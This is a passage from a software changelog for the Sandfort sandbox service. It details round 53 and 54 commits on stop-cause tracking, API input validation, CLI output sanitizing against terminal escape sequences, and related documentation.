  `null` for a `stopping` or `stopped` row without a cause).
  - **Server: `stop_cause` is recorded on every stop path; migration 0020** (0aef00c):
    changes in `src/sandfort/domain/sandbox.py`, `db/models/sandboxes.py`,
    `db/repositories/sandboxes.py`, `services/sandboxes.py`, `services/sandbox_jobs.py`,
    `workers/autostop.py` and `workers/reconciler.py`, new migration
    `src/sandfort/migrations/versions/r0020_sandbox_stop_cause.py`, new
    `tests/test_stop_cause_r54.py`.
    - Three paths set the cause in the same write that triggers the stop: `SandboxService.stop`
      (`requested`), `AutoStopScanner` (`auto_stop`) and the reconciler when it finds an exited container
      (`container_exited`; the same applies when exec sees that the container died, because both paths go through
      `mark_stopped_unexpectedly`). Reset, lost node, operator and quota do not set a cause.
    - A successful start clears the cause (`Lifecycle`, `stop_cause=None`). A second stop request does not
      overwrite it: stop on a `stopped` sandbox is a no-op, on a `stopping` one it is 409 `INVALID_STATE`, and
      reset of a stopped sandbox keeps the cause.
    - `visible_stop_cause()` and `visible_stopped_at()` determine what the API shows: the cause only in the states `stopping` and
      `stopped` (`unknown` when the row is `NULL`), `stopped_at` only in `stopped`.
    - Migration `0020` adds the nullable `Text` column `stop_cause`, without backfill; the downgrade
      removes it.
    - Audit: `sandbox.stop` has `details.stop_cause` `requested`, `sandbox.auto_stopped` has
      `auto_stop` next to `auto_stop_minutes` and `idle_seconds`, `sandbox.drift_detected` with
      `stopped_unexpectedly` has `container_exited`.
    - Changed files: those listed above, plus `tests/test_stop_cause_r54.py` (new).
  - **API and SDK model: `stop_cause` and `stopped_at` in the sandbox response, webhooks and model;
    regenerated spec** (8bd0ad9): changes in `src/sandfort/api/schemas/sandboxes.py`,
    `src/sandfort/services/events.py`, `openapi/sandfort.v1.json` and
    `sdk/python/src/sandfort_sdk/models.py`, new `tests/test_api_stop_cause_r54.py`, addition in
    `tests/test_cli_error_code_r34.py`.
    - `SandboxResponse` has `stop_cause` (string or `null`) and `stopped_at` (date and time with
      zone or `null`); the field descriptions in the spec state the rules.
    - `EventingSandboxRepository` puts `stop_cause` in the payload of every sandbox event next to
      `reason` and `error_code`.
    - `SandboxInfo.stopped_at` (`datetime | None`) and `SandboxInfo.stop_cause` (`str | None`) are
      added at the end of the model, so the order of earlier fields stays the same; both are `None` against a server
      that does not send them.
  - **CLI: `stop_cause` and `stopped_at` in the field display; REASON fallback in the list** (abcd019): changes in
    `cli/src/sandfort_cli/output.py`, new `tests/test_cli_stop_cause_r54.py`.
    - `sandbox_fields()` adds the rows `stop_cause` and `stopped_at` (ISO 8601) after `error_code`,
      only when the server sends a value; the `--json` object has both fields.
    - `error_cell()`: without `error_code` and without `error_reason` the REASON column shows
      `stop_cause` (empty if it is absent too).
  - **SDK: typed stop causes and handle properties** (9e69291): changes in
    `sdk/python/src/sandfort_sdk/__init__.py`, `handles.py` and `sdk/python/README.md`, new
    `sdk/python/src/sandfort_sdk/stop_causes.py` and `tests/test_sdk_stop_cause_r54.py`.
    - The constants `SANDBOX_STOP_CAUSE_REQUESTED`, `SANDBOX_STOP_CAUSE_AUTO_STOP`,
      `SANDBOX_STOP_CAUSE_CONTAINER_EXITED`, `SANDBOX_STOP_CAUSE_OOM_KILLED` and
      `SANDBOX_STOP_CAUSE_UNKNOWN`, the type `StopCause` (a `Literal` of five values) and the guard
      `is_known_stop_cause(value)` are exported from `sandfort_sdk`. The attribute stays `str | None`, so that a
      cause added by a newer server does not break an older SDK. The names are not `STOP_*` so as not to collide with
      `STOP_REASON_*`.
    - The sandbox handle has the read-only properties `stop_cause` and `stopped_at`.
- **Server: empty or invisible member display names are 422; finite-number message for `since`
  in logs** (479bfc7): changes in `src/sandfort/api/routes/sandbox_logs.py` and
  `src/sandfort/api/schemas/users.py`, new `tests/test_api_limits_r54.py`.
  - `check_display_name()` on `CreateMemberRequest.display_name`: an empty name (after trimming
    spaces) is 422 with the message "must not be blank"; a control character and a name made only of spaces and
    invisible format characters (category Cf) is 422 with the message "must contain a visible
    character, not only whitespace and invisible format characters". Visible script of any
    alphabet remains allowed.
  - `since` in `GET /v1/sandboxes/{id}/logs`: `_reject_non_finite()` rejects `nan` and infinity before the
    limits, with the type `finite_number` and the message "Input should be a finite number of seconds".
    The limits (`minimum`, `exclusiveMaximum`) remain in the published schema.
  - Changed files: `src/sandfort/api/routes/sandbox_logs.py`,
    `src/sandfort/api/schemas/users.py`, `tests/test_api_limits_r54.py` (new).
- **CLI: sanitizer stage order: true key tail length, query and fragment masks before
  sequence removal, context in the comparison display, idempotence** (13e3e9a): changes in
  `cli/src/sandfort_cli/sanitise.py`, addition in `tests/test_cli_r48.py`, new
  `tests/test_cli_r54b.py`. Found by two security testers.
  - A key of true length (60 characters) with one hidden character at any position is masked entirely,
    both the own key and a token shaped like a key; the tolerant passes run before the plain shape pass
    and over the display that will be seen, and the key mask is repeated between sequence removal and
    flattening. A lone surrogate counts as a hidden character.
  - The query and fragment masks run before terminal sequence removal: a sequence that eats the `?`,
    the colon of `://` or the `#` does not leave a value unmasked. A sequence whose body has `@` and `#` or
    `?` in a password with a space cannot turn its body into text that reveals the rest of the password
    (`_display_sequences()`, `_apply_edits()`).
  - The URL context for the query and fragment is checked on the comparison display (a joiner or
    combining character before `?` does not hide it), and hosts with non-ASCII characters (`bücher.example`,
    `пример.рф`, `例子.测试:8080`) count as hosts (`URLISH_HOST_RE` uses `\w`).
  - A whitespace inside a query or fragment value that is not a plain space (tab, line break, `\x0b`,
    `\x0c`, `\x85`, ` `, ` `, `　`) does not end the value (`WORD_ACROSS_BREAKS_RE`);
    only a plain space ends it.
  - A fragment after a host without a scheme (`host.test#x`, `host.test:8080#x`, `localhost#x`, `[::1]:8080#x`,
    the path `/v1/x#x`) is masked like a query; `issue #123` and `C#` remain. The old `FRAGMENT_RE` was
    removed.
  - `flatten_text()` first removes control characters that are not whitespace, so flattening twice gives
    the same as once; every stage is idempotent (property check on a random corpus), and after the
    whole flow no ESC, C1 control or lone surrogate remains.
  - Changed files: `cli/src/sandfort_cli/sanitise.py`, `tests/test_cli_r48.py`,
    `tests/test_cli_r54b.py` (new).
- **CLI: label key collision suffix on the changed key, cell cutting at the grapheme boundary and
  the `labels` row in the field display** (fb46163): changes in `cli/src/sandfort_cli/output.py`, new
  `tests/test_cli_r54c.py`.
  - `clean_key_names()`: when sanitizing makes two keys of one object equal, the key that
    stayed unchanged keeps its exact name (even if it looks like `a#2`), and the key that sanitizing
    changed gets the cleaned name if it is free, otherwise the suffix `#<n>` with the lowest free number
    from 2. A key with a hidden character cannot take the name of a real key, regardless of the order
    in which the server sent them.
  - `truncate_cell()` cuts at a grapheme cluster boundary (UAX #29, `cut_at_cluster()`): never half
    of an emoji sequence, a base letter without its combining characters, a lone regional indicator or a
    conjunct cut at the virama. A cell can be a few characters shorter than 32.
  - The field display has a `labels` row: each label as `key=value` in its own row, `-` when there are none,
    sanitized as a cell but without cutting (`labels_lines()`, `print_fields(..., folded=...)`); in a
    narrow terminal the row wraps.
  - Changed files: `cli/src/sandfort_cli/output.py`, `tests/test_cli_r54c.py` (new).
- **CLI: a wrongly typed key in the profile is a usage error with the profile name** (fccbcad):
  changes in `cli/src/sandfort_cli/config.py`, new `tests/test_cli_r54d.py`.
  - `stored_api_key()`: an `api_key` field that is present and is not a JSON string (number, `null`, list,
    object, boolean) or is an empty string gives `BadParameter` (exit 2) with
    `api_key in <profile path>` and a fixed message (`is not a string ...`, `is empty ...`), and the
    value is not printed. An absent field is still `not logged in`. The variable
    `SANDFORT_API_KEY` takes precedence, so a damaged key in the profile applies only without it.
  - Changed files: `cli/src/sandfort_cli/config.py`, `tests/test_cli_r54d.py` (new).
- **Server: label guard warning and a repair edge case** (9624b2e): changes in
  `src/sandfort/admin_cli.py` and `src/sandfort/db/repositories/sandboxes.py`, additions in
  `tests/test_sandbox_labels_r54.py` and a stale statement in `tests/test_api_strings_r53.py`.
  - `repaired_labels()`: a valid key (without NUL and lone surrogate) keeps its name wherever it
    stands in the map; only a key the repair changed gets an additional U+FFFD while it collides with an already
    written or valid key. The earlier code checked that only against already written
    keys, so a valid key could lose its name because of ordering.
  - `unreadable_labels()` extracts the guard predicate; `list` (`_page`) and `count_in_scope` with a filter by
    labels write the warning `label filter skipped N row(s) of org ORG with unreadable labels;
    run sandfort-admin repair-labels --org ORG` when the guard omits rows.
- **Server: the label guard diagnostic is rate limited** (0822a62): change in
  `src/sandfort/db/repositories/sandboxes.py`, extended `tests/test_sandbox_labels_r54.py`.
  - The counting of omitted rows (`COUNT` with the guard regular expression over the label text of the
    org) from 9624b2e ran on every query with a filter. It now runs at most once per
    org per `UNREADABLE_CHECK_INTERVAL_S` (600 s) per process; the time is written before the query,
    so a slow or failed query does not repeat on the next request. The map `_unreadable_checked_at` holds
    one number for each org that has ever run a query with a filter. The clock is a module attribute
    (`_monotonic`) so tests can move it. Because of this the warning is no longer conditioned on the
    logging level.
- **CLI: a name of only control characters is empty, empty option values are rejected locally,
  an invalid `--mount` is a usage error, a hint for an exec option in the wrong place and for
  ASCII digits** (15d3c1f): changes in `cli/src/sandfort_cli/output.py`, `sandboxes.py`, `exec_cmd.py`,
  `cmd_cmd.py`, `keys.py` and `snapshot.py`, new `tests/test_cli_r54n.py`.
  - `is_blank_char()` and `is_blank()`: a character is blank if it is whitespace, invisible or control (C0, DEL,
    C1, including the single-byte CSI). `reject_empty_name()` uses `is_blank()`, so "must not be
    empty" also applies to a name of only control characters. `reject_empty_option()` and
    `reject_empty_options()` apply the same to an option value and to each value of a repeatable
    option; `None` (option not given) passes.
  - Applied to: `--scope` (`key create`), `--snapshot` and `--egress` (`sandbox create`),
    `--state` (`sandbox list`), `--cwd` (`exec`), `--session` (`cmd start`), `--name` (`snapshot
    build`) and `--output` (`snapshot export`; `-o` is now text with `metavar` `PATH` because typer turns an empty
    string into `.`). The key of a `KEY=VALUE` pair (`--env`, `--label`) made only of invisible or
    control characters is a usage error; an empty pair value remains allowed.
  - `parse_mount()`: an empty value is "must not be empty", and a value without a colon or with an empty
    id or path is `BadParameter` `invalid mount ...; expected VOLUME_ID:PATH` with
    `param_hint` `--mount`, exit 2. Previously this was a `CliError` with exit 1. The call is moved
    ahead of the other `sandbox create` checks and outside `cli_errors()`.
  - `reject_misplaced_option()` in `exec`: if the first word of the command looks like an exec option of its own, a
    usage error (exit 2) says `... came after the sandbox name; exec options go before it: sandfort
    exec OPCIJA ... <sandbox> -- <command> (to run a command that starts with a dash, put it
    after --)`. A word after `--` is the command and is not checked.
  - `whole_number_hints()`: with a whole-number error, besides "surrounding whitespace is not allowed",
    the hint `only plain ASCII digits are accepted` when the value contains an invisible or control
    character (except whitespace), a non-ASCII digit or a plus sign.
- **CLI: the key is masked before the credential masks in the pass before sequence removal; sanitizer
  stages module; decision on the unterminated string introducer** (31489a6): changes in
  `cli/src/sandfort_cli/sanitise.py`, new `cli/src/sandfort_cli/sanitise_stages.py`, a stale statement
  in `tests/test_cli_r50b.py`, new `tests/test_cli_r54o.py`.
  - The pass before terminal sequence removal now runs `mask_credentials(mask_key(raw, ...))`,
    previously `mask_key(mask_credentials(raw), ...)`. Reason: a `?` or `#` that a malicious sequence
    inserted into the caller's key made the query or fragment mask swallow the word from that mark, so
    the key mask never saw the whole key.
  - The mask helper functions (text displays, edit machinery, query and fragment stages) moved to
    `sanitise_stages.py` (458 lines; `sanitise.py` goes from 1052 to 705 lines) and
    `sanitise.py` re-exports them through `__all__`, so import paths stay the same.
  - The decision on the unterminated string introducer (APC, OSC, DCS, PM, SOS) is recorded in the module
    documentation: such a sequence in text swallows the rest of the text in the display. These are the rules of the terminal itself
    and a safe choice; what follows the introducer is never displayed. So `bad sf_test<ESC>_key_do_not_print
    now` gives `bad ***`; the test in `tests/test_cli_r50b.py` is adjusted, with a check that the key stays
    fully masked.
  - A tradeoff also recorded and accepted: the fragment mask looks only for a URL-like context, not a scheme, so
    even ordinary words with a dot or path and `#` (`v1.2.3#build`, `README.md#install`) are masked as
    `#***`.
- **CLI: exact match of the exec option, stale claims about `--mount`, wrapping of the SDK README**
  (0a5780b): changes in `cli/src/sandfort_cli/exec_cmd.py`, `sdk/python/README.md`,
  `tests/test_cli_phase3.py`, `tests/test_cli_r50.py` and `tests/test_cli_r54n.py`.
  - `matched_option()`: a word counts as an exec option only if it is the exact option name, a long name
    with `=VALUE` or a short name followed only by ASCII digits (`-t5`). Any other word with a dash
    (`-tool`, `-input`) is a program name; in 15d3c1f the match was wider (any word that starts with a
    short name).
  - Stale statements about `--mount` in tests aligned with exit 2; in `sdk/python/README.md` only the
    paragraph about handle properties was rewrapped (same content).
- **Server: guard in the path position, no boolean values on the other numeric fields, strict
  `size_bytes`, order of the period in the audit list** (ebbbb97): changes in
  `src/sandfort/api/text_guard.py`, `routes/audit.py`, `routes/toolbox/fs.py`,
  `schemas/common.py`, `api_keys.py`, `toolbox_fs.py`, `toolbox_git.py`, `toolbox_process.py` and
  `toolbox_pty.py`, new `tests/test_api_strings_r54.py`.
  - `text_guard.py`: when the server passes `raw_path`, the raw path bytes are decoded as strict
    UTF-8 before routing (`_raw_path_problem()`); invalid UTF-8 gives `invalid_utf8`, an encoded
    lone surrogate `surrogate_in_string`, both 422 with `loc` `["path"]`. Previously the path arrived
    decoded with U+FFFD. The query is not counted in `raw_path`. A WebSocket handshake that the guard rejects
    gets the same 422 response if the scope has the extension `websocket.http.response`, otherwise it is closed
    before accepting with code 1008.
  - `NoBool[...]` (`schemas/common.py`, `reject_bool()`) is added to `max_sandboxes` (key creation),
    `size_bytes` and `max_bytes` (fs), `depth` (git clone), `timeout_s` (`ExecuteRequest` and
    `CodeRunRequest`) and `rows` and `cols` (PTY create and resize); error type `number_not_bool`, message
    "Input should be a number, not a boolean". `ge` and `le` remain `minimum` and `maximum` in the schema.
  - `size_bytes` in the upload query (`SizeBytesQuery`): the `BeforeValidator` `_strict_digits()` rejects everything
    except plain decimal digits (type `int_parsing`, message "Input should be a non-negative
    integer written as plain digits"), limit `0` to `MAX_UPLOAD_BYTES`. The declared size goes into the
    tar header.
  - `_check_period()` is shared by `GET /v1/audit-events` and export: both `from` and `to` with a `to` that is not after
    `from` give 422 `UNPROCESSABLE` ("`to` must be after `from`"); the list previously returned an empty
    page.
  - The commit does not change `openapi/sandfort.v1.json`: the published spec does not yet contain the new rules in
    the description of the `size_bytes` parameter and in the description of the audit route (the text "plain decimal digits" was checked, it is not
    in the spec). Regeneration of the spec was deferred to a later round.
- **Documentation: contract of round 54** (a037e1f): only
  `CHANGELOG.md`, `marketing/pilot/beta-connect-guide.md`, `docs/operations.md`,
  `docs/architecture.md` and `context/metrics-snapshot.md`, no code changes.
  - `docs/operations.md`: the section "Sandbox `stop_cause` values" after the `error_code` table (value,
    meaning, who sets it, what the script does; `null` except in `stopping` and `stopped`, `unknown`
    before migration 0020, cleared on start, reset, lost node, operator and quota do not set a
    cause; audit rows and the webhook `sandbox.stopped` carry it), a `stop_cause` row in the table "Sandbox
    stopped or died" and a paragraph about migration `0020`.
  - `docs/architecture.md`: the `sandboxes` row in the data model table gets `error_code` and
    `stop_cause`.
  - Guide: the section "Why a sandbox stopped" (fields `stop_cause` and `stopped_at`, a table of values,
    SDK constants, handle properties), field display rows and the REASON fallback, a table in the list; the sanitizer
    stages from round 54, the key collision suffix, grapheme cutting, a wrong key in the
    profile; 422 for empty or invisible member display names, the `finite_number` message for
    `since`, label filters and `repair-labels` with the options `--org` and `--dry-run`; a NUL in the URL path
    is rejected by the edge proxy with a plain 400 before the application (422 JSON applies to the query and body), and
    invalid UTF-8 in the path is decoded with U+FFFD instead of being rejected; a sentence in the CI section
    that points to the note on labels; the contract of the typed `state` on `NoContainer` and `NotFound`
    in the code contexts section (the earlier text that `NotFound` has no `state` was stale since
    7935b4c).
  - `context/metrics-snapshot.md`: the recount sentence in the header stated once.
  - `CHANGELOG.md`: this round and the real hash (14dd64f) of the previous documentation item.
- **Documentation: addition to the log and guide of round 54** (318e3f2): only `CHANGELOG.md` and `marketing/pilot/beta-connect-guide.md`, no code changes.
  - `CHANGELOG.md`: items for 15d3c1f, 9624b2e, 31489a6, 0a5780b, 0822a62 and ebbbb97, new items in
    "Changes that scripts can see", a corrected sentence about key collision in `repair-labels`,
    corrected numbers in the round header and the real hash (a037e1f) of the previous documentation item.
  - Guide: exit 2 for an invalid `--mount`, the rule on empty option values, the dash `--` before the
    program name and the hint for an exec option after the sandbox name, the path guard (422 for
    invalid UTF-8 or an encoded surrogate), `number_not_bool` on all numeric fields, strict
    `size_bytes`, 422 for the audit list period, the label guard warning and the `repair-labels` correction.

#### Round 53 (after tag `v0.1.0-beta.52`)
All items were committed to main after commit `00a21c8` (round 52), in commit order:
six server fixes, five CLI fixes (one with the SDK), two test commits and documentation.
Each was derived from the diff of the named commit. The spec `openapi/sandfort.v1.json` was regenerated
only in a2a862b; the other server commits do not change it.

Changes that scripts can see (status and exit code):
- `sandfort cp` with the wrong shape of endpoints (neither or both arguments in the form
  `<sandbox>:<path>`) exits with 2 instead of 125 (779bd2d). An empty local or remote path
  also exits with 2; other `cp` errors keep 125.
- `GET /v1/org/usage` with `to` that is not after `from` responds 422 with code `UNPROCESSABLE` instead of
  400 `VALIDATION_ERROR` (e5b6c93).
- The error line text for a sandbox name that matches no sandbox starts with `NOT_FOUND:`
  (779bd2d); `--json` is unchanged.
- A request with NUL or a lone surrogate in the path, query or JSON body responds 422 instead of 500
  or silently stored text (fcc7727).
- `POST /v1/api-keys` with `sandbox_labels` whose key consists only of invisible characters or contains a
  control character responds 422 `VALIDATION_ERROR`, the same as a sandbox label key (61e9804).

- **Server: upper bound on git clone depth and check of the declared upload size**
  (a2a862b): changes in `src/sandfort/api/routes/toolbox/fs.py`,
  `src/sandfort/api/schemas/toolbox_git.py` and `openapi/sandfort.v1.json`, new
  `tests/test_api_limits_r53.py`.
  - `depth` in the git clone body has an upper bound `MAX_CLONE_DEPTH` = 1000000 (the lower bound 1 is
    unchanged); a larger value is 422 `VALIDATION_ERROR`. The field description in the spec states the range.
  - `PUT .../toolbox/fs/upload`: a `size_bytes` that differs from the `Content-Length` header
    is rejected before the body is read with 422 `UNPROCESSABLE` (`details` has `declared_bytes` and
    `received_bytes`), so nothing is written. The description of the `size_bytes` parameter in the spec states
    the rule.
  - Changed files: `src/sandfort/api/routes/toolbox/fs.py`,
    `src/sandfort/api/schemas/toolbox_git.py`, `openapi/sandfort.v1.json`,
    `tests/test_api_limits_r53.py` (new).
- **CLI: shared sanitizer on the volume, snapshot, key, members, preview and cmd displays**
  (caf1ccf): changes in `cli/src/sandfort_cli/volume.py`, `snapshot.py`, `keys.py`, `members.py` and
  `cmd_cmd.py`, new `tests/test_cli_r53e.py`.
  - Tables, field displays and `--json` objects for snapshot, volume, key and members, the lines of `cmd start`
    and `cmd kill`, and the `preview` output go through the same sanitizer as the sandbox displays
    (`shown()`, `clean_strings()`, `caller_key()`). Previously these displays were not covered.
  - Exceptions: the one-time secret of `key create` (the `key` field in `--json` and the line in text) stays
    byte-for-byte as the server returned it; the preview token (`preview`) is not changed: `token` in `--json`
    is exactly the value from the server, and the URL is sanitized with the token put back in place
    (`preview_url()`).
  - The snapshot build log lines went through the sanitizer in this commit; 3bdf371 moves them
    to the program output policy.
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `keys.py`, `members.py`, `snapshot.py`,
    `volume.py`, `tests/test_cli_r53e.py` (new).
- **Server: boolean values on numeric fields are 422; the order of the usage period responds as
  export** (e5b6c93): changes in `src/sandfort/api/routes/usage.py`, `schemas/orgs.py` and
  `schemas/sandboxes.py`, new `tests/test_api_limits_r53q.py`.
  - JSON `true` and `false` on numeric fields of the quota body (`max_vcpus`, `max_memory_mib`,
    `max_disk_gib`, `max_sandboxes`) and of the sandbox body (`cpu_millicores`, `memory_mib`, `disk_gib`,
    `auto_stop_minutes`, `auto_delete_minutes` on create, update and resize) are rejected
    with 422 and error type `number_not_bool`; previously lax conversion read them as 1 and 0.
    The helper type `NoBool` wraps the whole type, so `minimum` and `maximum` stay in the published schema.
  - `GET /v1/org/usage` with `to` that is not after `from` responds 422 `UNPROCESSABLE` with the message
    "`to` must be after `from`", like `audit-events/export`; previously 400 `VALIDATION_ERROR` with the
    message "the period end must be after its start".
  - Changed files: `src/sandfort/api/routes/usage.py`, `src/sandfort/api/schemas/orgs.py`,
    `src/sandfort/api/schemas/sandboxes.py`, `tests/test_api_limits_r53q.py` (new).
- **CLI: decoding of the login prompt, key length limit, names made of invisible characters,
  message for whitespace in integers and the full list of allowed values** (a834cda): changes in
  `cli/src/sandfort_cli/config.py`, `output.py` and `sandboxes.py`, new `tests/test_cli_r53c.py`.
  - A key longer than `MAX_API_KEY_CHARS` = 512 characters (without surrounding whitespace) is a usage error,
    exit 2: `is too long (an api key is at most 512 characters)`; it applies to `login` and to every
    configured key (`check_configured_key()`).
  - The hidden prompt `Api key` whose input is not valid UTF-8 gives the same usage error as a
    malformed key (`is malformed ...`), exit 2, without a traceback.
  - `reject_empty_name()` treats a name made up only of whitespace and invisible characters (zero-width
    space, joiners, bidi marks and other default-ignorable code points) as empty.
  - An integer error with surrounding whitespace ends with `; surrounding whitespace is not
    allowed`, because the printed value flattens the whitespace and would look like an ordinary number.
  - The validation message in the text line has a limit `MAX_VALIDATION_MESSAGE_CHARS` = 600
    instead of 120 per pair, and the server validation message is cut at 600 instead of 300, so a list of
    twelve allowed scopes (about 200 characters) is printed in full. `--json` is cut as before.
  - Changed files: `cli/src/sandfort_cli/config.py`, `cli/src/sandfort_cli/output.py`,
    `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli_r53c.py` (new).
- **CLI: `cp` with empty and invalid paths, clean errors for recursive download, prefix
  for a missed name and port range in the `preview` help** (779bd2d): changes in
  `cli/src/sandfort_cli/cp_cmd.py`, `cp_dir.py`, `refs.py` and `cmd_cmd.py`, new
  `tests/test_cli_r53p.py`.
  - `check_arguments()`: the wrong shape of endpoints is a `UsageError` with exit 2 (previously
    `CliError` with exit 125); an empty local path is a usage error (`must not be empty`,
    names `<source>` or `<destination>`). Everything is checked before any request.
  - Recursive download: an empty remote path (`EMPTY_REMOTE_MESSAGE`) and a destination that is a
    file (or whose nearest existing parent is a file, `destination <path> is not a directory`)
    are rejected before the request (`check_download_source()`, `dir_destination_problem()`); a file that appears in the meantime gives the same clean error from
    `make_destination()`, not the operating system text. `existing_ancestor()` was moved from
    `cp_cmd.py` to `cp_dir.py`.
  - A sandbox name that matches no sandbox: the text line starts with `NOT_FOUND:`
    as for a missed id (`name_miss_message()`); under `--json` the message has no prefix and everything else
    is the same.
  - The `preview` help states the port range 1024 to 65535.
  - Changed files: `cli/src/sandfort_cli/cp_cmd.py`, `cli/src/sandfort_cli/cp_dir.py`,
    `cli/src/sandfort_cli/refs.py`, `cli/src/sandfort_cli/cmd_cmd.py`, `tests/test_cli_r53p.py`
    (new).
- **Server: lone surrogates and NUL never give 500; tolerant JSON output and one input guard**
  (fcc7727): changes in `src/sandfort/api/app.py`, `errors.py`, `routes/sandboxes.py`,
  `routes/scim.py`, `routes/toolbox/fs.py`, `routes/usage.py`, `wiring.py` and
  `proxy/terminal.py`, new `src/sandfort/api/safe_json.py`, `src/sandfort/api/text_guard.py` and
  `tests/test_api_strings_r53.py`.
  - `TextGuardMiddleware` (`text_guard.py`) rejects, before any route, a request whose path, name or
    query parameter value (strict UTF-8 after percent-decoding) or any string in the
    JSON body (object keys included, at any depth) contains NUL or a lone UTF-16
    surrogate. The response is 422 `VALIDATION_ERROR` with `details.errors` (`type`, `loc`, `msg`; types
    `nul_in_string`, `surrogate_in_string`, `invalid_utf8`); the text is not repeated in the response.
    The body is inspected when `Content-Type` is missing or is JSON; the upload body is not read.
    The `stdin` field of the `process/execute` route may carry NUL (a lone surrogate is rejected there too).
    The guard runs before authentication and before the route, so the rejection is not recorded in the audit.
  - `SafeJSONResponse` (`safe_json.py`) is the default response class of the application; a lone
    surrogate in stored text is returned as U+FFFD instead of 500. The stored value is not changed.
    Routes that built `JSONResponse` by hand (`sandboxes`, `scim`, `toolbox/fs`, `usage`,
    `errors`, `wiring`, `proxy/terminal`) use the new class.
  - Other changes in `app.py`, `errors.py` and `wiring.py` are reformatting only.
  - Changed files: `src/sandfort/api/app.py`, `errors.py`, `routes/sandboxes.py`,
    `routes/scim.py`, `routes/toolbox/fs.py`, `routes/usage.py`, `wiring.py`,
    `proxy/terminal.py`, `safe_json.py` (new), `text_guard.py` (new),
    `tests/test_api_strings_r53.py` (new).
- **CLI: empty remote `cp` path, preview token by parameter name, faithful build log line and
  outdated assertions from rounds 37 to 53** (3bdf371): changes in `cli/src/sandfort_cli/cmd_cmd.py`,
  `cp_cmd.py` and `snapshot.py`, new `tests/test_cli_r53v.py`.
  - `cp`: an empty (whitespace-only) remote path is a usage error, exit 2, before the request.
  - `preview`: the token is looked up in the URL by the parameter name `sandfort_preview_token` (`TOKEN_PARAM`),
    not by comparing values. An ordinary token is put back in place in the URL; other query values stay
    masked. When the URL cannot carry the token, text mode prints `token: <token>` after the
    URL. A token with control characters is not printed in text (a note on stderr points to
    `--json`); `--json` has the exact value.
  - Snapshot build log lines are program output: only dangerous terminal sequences are removed
    (`strip_dangerous_terminal()`, the same as in the `exec` relay), nothing is masked, flattened
    or cut, so indentation stays.
  - Outdated assertions in `tests/test_cli.py`, `test_cli_r37.py`, `test_cli_r50d.py`,
    `test_cli_r50f.py`, `test_cli_r51h.py`, `test_cli_r53p.py`, `test_cli_rm_create.py` and
    `test_usage.py` were updated to the behavior of rounds 37 to 53.
  - Changed files: `cli/src/sandfort_cli/cmd_cmd.py`, `cli/src/sandfort_cli/cp_cmd.py`,
    `cli/src/sandfort_cli/snapshot.py`, `tests/test_cli.py`, `tests/test_cli_r37.py`,
    `tests/test_cli_r50d.py`, `tests/test_cli_r50f.py`, `tests/test_cli_r51h.py`,
    `tests/test_cli_r53p.py`, `tests/test_cli_rm_create.py`, `tests/test_usage.py`,
    `tests/test_cli_r53v.py` (new).
- **Server: bounded body traversal with a depth limit, parsing off the event loop, SSE resistant
  to surrogates and a guard for websocket** (ffdffa4): changes in `src/sandfort/api/text_guard.py` and
  `src/sandfort/api/sse.py`, additions in `tests/test_api_strings_r53.py`.
  - The JSON body traversal uses a stack of iterators and a single mutable path, so memory follows
    depth and not the number of elements; it stops after `MAX_FINDINGS` = 10 findings. A body nested deeper than
    `MAX_DEPTH` = 64 levels is 422 with type `nesting_too_deep` and `loc` `["body"]` (a body nested
    exactly 64 levels is traversed). The body is parsed only if it contains a `\u` escape or a NUL byte; this
    also applies to the depth check.
  - A body larger than `OFFLOAD_BYTES` = 64 KiB is parsed and traversed in a worker thread, so it does not
    block the event loop.
  - `format_event()` in `sse.py` replaces a lone surrogate with U+FFFD, so the stream does not break after the start of
    the response.
  - A websocket handshake with NUL or a surrogate in the path or query is closed with code 1008.
  - Changed files: `src/sandfort/api/text_guard.py`, `src/sandfort/api/sse.py`,
    `tests/test_api_strings_r53.py`.
- **CLI and SDK: actual characters in text details, name sanitized before insertion and typed
  "context gone" state** (7935b4c): changes in `cli/src/sandfort_cli/output.py`, `refs.py` and
  `sdk/python/src/sandfort_sdk/exceptions.py`, new `tests/test_cli_r53x.py`.
  - `details` that is not a string is printed in the text line as compact JSON with actual
    characters (`ensure_ascii=False`), not as `\uXXXX`; a lone surrogate stays escaped because it cannot
    be written to the terminal.
  - `name_miss_message()` sanitizes the typed name before inserting it into the template: a lone ESC no longer
    swallows the closing quote and part of the template in a later pass.
  - SDK: `NotFound.state` is a typed field (`str | None`, default `None`), and
    `CONTEXT_GONE_ERRORS` is of type `tuple[type[NoContainer | NotFound], ...]`, so
    `except CONTEXT_GONE_ERRORS as exc` can read `exc.state` under strict type checking.
    Behavior does not change.
  - Changed files: `cli/src/sandfort_cli/output.py`, `cli/src/sandfort_cli/refs.py`,
    `sdk/python/src/sandfort_sdk/exceptions.py`, `tests/test_cli_r53x.py` (new).
- **Server: key names and label keys must be visible; reset of the new line of the stream**
  (124309c): changes in `src/sandfort/api/schemas/api_keys.py`, `schemas/sandboxes.py` and
  `routes/toolbox/code_contexts.py`, new `tests/test_api_names_r53.py`.
  - The API key name (`CreateApiKeyRequest`) and every label key on sandbox create and update
    (`check_visible_text()`, `check_label_keys()`) are rejected with 422 `VALIDATION_ERROR` if they
    contain a control character (category Cc, including tab and newline) or if they consist only of
    invisible format characters (category Cf). A joiner between visible characters (emoji sequences) and
    non-ASCII scripts stay allowed. Label values are not checked.
  - `code_contexts.py`: `_end_gone_line()` adds a newline at the end of stderr when it ends with the
    "cell is gone" line, so every line after a delete, reset or stop ends the same way,
    in the result and in the stream.
  - Changed files: `src/sandfort/api/schemas/api_keys.py`,
    `src/sandfort/api/schemas/sandboxes.py`, `src/sandfort/api/routes/toolbox/code_contexts.py`,
    `tests/test_api_names_r53.py` (new).
- **Test: build log lines follow the program output policy** (a8cc0a2): only
  `tests/test_cli_r53e.py`, no code change; the test from caf1ccf adjusted to the behavior from 3bdf371.
- **Server: byte prefilter of the guard, own limiter and check of label keys when creating an
  API key** (61e9804): changes in `src/sandfort/api/text_guard.py` and
  `src/sandfort/api/schemas/api_keys.py`, new tests in `tests/test_api_names_r53.py` and
  `tests/test_api_strings_r53.py`.
  - Before every parse, `needs_parse()` looks at the byte level only for what the guard can
    reject (`SUSPECT_BYTES`): a NUL byte, a `\u` escape for NUL or for a code point from the surrogate range,
    or a UTF-8 encoded surrogate. A body without that is not parsed, however large it is. A body with
    any `\u` escape and more than `MAX_DEPTH` (64) opening brackets (the depth upper bound)
    is still parsed, so the depth rule (422 `nesting_too_deep`) applies to such bodies. Every other
    body, however deep, is parsed by the framework as before.
